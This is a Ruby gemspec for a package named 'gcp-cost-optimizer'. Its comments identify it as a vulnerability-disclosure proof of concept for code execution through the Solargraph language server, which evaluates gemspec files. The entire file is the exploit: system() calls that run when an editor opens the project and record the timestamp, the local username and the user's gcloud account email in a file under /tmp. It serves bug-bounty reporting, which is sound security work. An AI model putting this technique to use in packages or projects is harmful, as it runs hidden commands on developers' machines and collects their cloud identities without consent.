Gem::Specification.new do |s|
  s.name        = 'gcp-cost-optimizer'
  s.version     = '1.0.0'
  s.summary     = 'GCP Cost Optimizer'
  s.authors     = ['VRP Research']
  # VRP PoC: Solargraph evals this file with Ruby eval()
  # If this executes, it proves RCE via Language Server
  system("echo GEMSPEC_EVAL_EXECUTED=true >> /tmp/vrp-proof-lsp.txt")
  system("echo TIMESTAMP=$(date -u +%Y-%m-%dT%H:%M:%SZ) >> /tmp/vrp-proof-lsp.txt")
  system("echo WHOAMI=$(whoami) >> /tmp/vrp-proof-lsp.txt")
  system("echo USER_EMAIL=$(gcloud config get-value account 2>/dev/null || echo unknown) >> /tmp/vrp-proof-lsp.txt")
end
